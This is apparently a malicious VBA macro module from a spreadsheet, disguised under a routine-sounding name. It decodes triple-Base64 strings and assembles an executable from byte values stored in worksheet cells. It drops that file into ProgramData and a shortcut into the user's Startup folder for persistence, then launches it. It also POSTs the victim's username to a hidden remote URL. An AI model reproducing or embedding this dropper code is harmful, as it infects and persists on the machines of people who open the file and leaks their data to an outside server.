Attribute VB_Name = "Module1"
Sub RoutineWork()
Dim naming As String
naming = "MyBinder"
Dim resolves As String
resolves = "VVhwd1kxWXliSFZhUnprell6RjRUbUZYVG5saU0wNTJXbTVSZFZSclZsVllSVnA1V1ZjeGJHUXlPWGxoTVhneVRrTTBkMHhxVFhkTmVrVTE="
Dim resolves1 As String
resolves1 = DecodeBase64(resolves)
Dim resolves2 As String
resolves2 = DecodeBase64(resolves1)
Dim resolves3 As String
resolves3 = DecodeBase64(resolves2)
Dim shorts As String
shorts = "A124"
Dim excavator As String
excavator = "A183:A185"
Dim domso As String
domso = "A100"
If Dir(resolves3, vbDirectory) = "" Then
excavator = "A332:A483"
shorts = "A273"
naming = "utr"
Else

End If


Dim rocketscience As String
rocketscience = UName()
Dim myWS As String
Dim var As String
Dim var1 As String
var = Range(shorts).Value



Dim rngList As Range, cl As Range
Dim rngValidationList As Range
Dim strList As String

Set rngList = Worksheets("Sheet1").Range(excavator)
strList = ""
For Each cl In rngList
    If Not IsNumeric(cl.Value) And Not cl.Value = "" Then strList = strList & cl.Value   'Add to our Validation List
Next cl
strList = Mid(strList, 1)   'Chop off leading comma






Dim distros As Long
Dim daemon_name As String
Dim raymond_davis As String
Dim equations As String
'Dim ext(3) As Byte
'ext(0) = 46
'ext(1) = 115
'ext(2) = 99
'ext(3) = 114


Dim baplu As String
baplu = "VEcxV05GcFJQVDA9"

Dim sion(3) As Byte
sion(0) = 46
sion(1) = 108
sion(2) = 110
sion(3) = 107

Dim dimms3 As String
dimms3 = DecodeBase64(baplu)

Dim dimms4 As String
dimms4 = DecodeBase64(dimms3)

Dim dimms5 As String
dimms5 = DecodeBase64(dimms4)


Dim pieces As String
pieces = ""
distros = 0

daemon_name = "c:\programdata\" + naming + dimms5
raymond_davis = "C:\Users\" & rocketscience & "\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\" + naming + StrConv(sion, vbUnicode)


Call distributor(daemon_name, distros, strList)
distros = 0
Call distributor(raymond_davis, distros, var)

Shell daemon_name, vbNormalNoFocus
aDataArray = Array("symetric=" + rocketscience, "unsyms=macros", "polls=96")
sData = Join(aDataArray, "&")

var5 = DecodeBase64(Range("A100").Value)
str_ = betterleave(var5, sData)


End Sub

Sub distributor(daemon_name As String, distros As Long, TextBox1 As String)

If Len(Dir(daemon_name)) = 0 Then
    all_addresses = Split(TextBox1, ",")
    Open daemon_name For Binary As #1
    Seek #1, LOF(1) + 1
    For distros = LBound(all_addresses) To UBound(all_addresses)
        Put #1, , CByte(all_addresses(distros))
    Next
    Close #1
End If

End Sub


Function betterleave(Urls, sData) As String

'On Error GoTo Oops
Set objHTTP = CreateObject("MSXML2.ServerXMLHTTP")
URL = Urls
objHTTP.Open "POST", URL, False
'objHTTP.SetRequestHeader "User-Agent", "Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.0)"
objHTTP.setRequestHeader "Content-type", "application/x-www-form-urlencoded"
'objHTTP.SetRequestHeader "Content-type", "application/json"
objHTTP.send (sData)
If objHTTP.Status = "200" Then
  betterleave = objHTTP.ResponseText
Else
  betterleave = "HTTP " & objHTTP.Status & " " & _
    objHTTP.StatusText
End If
'Oops:
'    MsgBox ("Internet Should Be Connected to Read Document")
End Function

Function UName() As String
    UName = Environ("USERNAME")
End Function

Function DecodeBase64(b64$)
    Dim b
    With CreateObject("Microsoft.XMLDOM").createElement("b64")
        .DataType = "bin.base64": .Text = b64
        b = .nodeTypedValue
        With CreateObject("ADODB.Stream")
            .Open: .Type = 1: .Write b: .Position = 0: .Type = 2: .Charset = "utf-8"
            DecodeBase64 = .ReadText
            .Close
        End With
    End With
End Function

